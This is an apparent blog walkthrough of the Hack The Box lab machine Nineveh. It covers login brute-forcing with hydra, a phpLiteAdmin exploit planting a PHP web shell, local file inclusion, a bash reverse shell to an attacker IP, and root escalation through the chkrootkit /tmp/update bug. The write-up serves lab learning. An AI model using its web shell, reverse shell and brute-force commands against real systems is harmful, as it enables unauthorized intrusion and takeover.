---
title: "Hackthebox Nineveh Walkthrough"
description: "Hackthebox Nineveh Walkthrough"
date: 2026-12-08 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Nineveh,Walkthrough,Linux]
image :
    path : /assets/img/nineveh/banner.png
---

- Nineveh is a Linux Medium Level Machine . it runs two web apps , a php login on http and a phpLiteAdmin panel on https . i brute force both logins , use a known phpLiteAdmin exploit to write a php file through a sqlite database and then chain it with a local file inclusion to execute code as www-data . a hidden ssh key inside a png gets me the amrois user , and finally a root cron that runs chkrootkit lets me escalate to root with the well known /tmp/update trick .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Nineveh]
└─$ nmap -sC -sV -p- 10.129.2.62 --min-rate=5000 -oN nine.nmap
PORT    STATE SERVICE  VERSION
80/tcp  open  http     Apache httpd 2.4.18 ((Ubuntu))
443/tcp open  ssl/http Apache httpd 2.4.18 ((Ubuntu))
| ssl-cert: Subject: commonName=nineveh.htb/organizationName=HackTheBox Ltd
```

- the cert gave me the hostname `nineveh.htb` which i added to my hosts file .

![](/assets/img/nineveh/20260106200327.png)

- the http site had a department login page with a hint in an html comment .

```
<!-- @admin! MySQL is been installed.. please fix the login page! ~amrois -->
```

- the https site had a db login which turned out to be phpLiteAdmin .

![](/assets/img/nineveh/20260106201855.png)

![](/assets/img/nineveh/20260106202110.png)

![](/assets/img/nineveh/20260106202119.png)

- i brute forced the phpLiteAdmin login with hydra and got `password123` .

```
hydra -l none -P /usr/share/wordlists/rockyou.txt 10.129.2.62 https-post-form "/db/index.php:password=^PASS^&remember=yes&login=Log+In&proc_login=true:Incorrect password" -V -t 50 -I
[443][http-post-form] host: 10.129.2.62   login: none   password: password123
```

- and i brute forced the department login too .

```
[80][http-post-form] host: 10.129.2.62   login: none   password: 1q2w3e4r5t
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- inside the department panel the `notes` parameter was including a file , which told me there was a local file inclusion .

`http://nineveh.htb/department/manage.php?notes=files/ninevehNotes.txt`

![](/assets/img/nineveh/20260106210534.png)

![](/assets/img/nineveh/20260106210854.png)

![](/assets/img/nineveh/20260106211258.png)

- so i used the known phpLiteAdmin exploit to create a sqlite database with a php payload in a table , saving it with a `.php` extension on disk .

`https://www.exploit-db.com/exploits/24044`

```
<?php system($_REQUEST ["cmd"]); ?>
```

![](/assets/img/nineveh/20260106211405.png)

![](/assets/img/nineveh/20260106211521.png)

![](/assets/img/nineveh/20260106211527.png)

- then i used the LFI to include that database file and executed commands through the cmd parameter .

```
http://nineveh.htb/department/manage.php?notes=/var/tmp/ninevehNotes.txt.hack.php&cmd=whoami
```

![](/assets/img/nineveh/20260106211924.png)

![](/assets/img/nineveh/20260106212008.png)

- i turned that into a reverse shell and caught it as www-data .

```
/bin/bash -c 'bash -i >& /dev/tcp/10.10.14.61/1234 0>&1'
```

![](/assets/img/nineveh/20260106212125.png)

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Nineveh]
└─$ penelope -p 1234
[+] Got reverse shell from nineveh~10.129.2.62-Linux-x86_64 😍️ Assigned SessionID <1>
www-data@nineveh:/var/www/html/department$ whoami
www-data
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- enumerating the box i found a secure notes folder on the https vhost with a png that had data appended to it . hidden inside was a tar archive holding amrois ssh private key .

```
www-data@nineveh:/var/www/ssl/secure_notes$ ls
index.html  nineveh.png
```

```
secret/nineveh.priv
-----BEGIN RSA PRIVATE KEY-----
MIIEowIBAAKCAQEAri9EUD7bwqbmEsEpIeTr2KGP/wk8YAR0Z4mmvHNJ3UfsAhpI
....[snip]....
-----END RSA PRIVATE KEY-----
```

- i used that key to ssh in as amrois and grabbed the user flag .

```
www-data@nineveh:/tmp$ ssh -i id_rsa amrois@nineveh.htb
amrois@nineveh:~$ cat user.txt
```

- running pspy showed a root process executing chkrootkit on a cron .

```
amrois@nineveh:~$ ./pspy64
2026/01/06 10:18:03 CMD: UID=0     PID=22495  | /bin/sh /usr/bin/chkrootkit
```

- that version of chkrootkit has a classic bug where it executes an unquoted `$file_port` , so dropping an executable called `update` in /tmp gets run as root .

`https://www.exploit-db.com/exploits/33899`

```
amrois@nineveh:/tmp$ wget http://10.10.14.61:8000/update
amrois@nineveh:/tmp$ chmod +x update
```

- when the cron fired my update file ran as root and gave me a root shell .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Nineveh]
└─$ penelope -p 4343
[+] Got reverse shell from nineveh~10.129.2.62-Linux-x86_64 😍️ Assigned SessionID <1>
root@nineveh:~# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
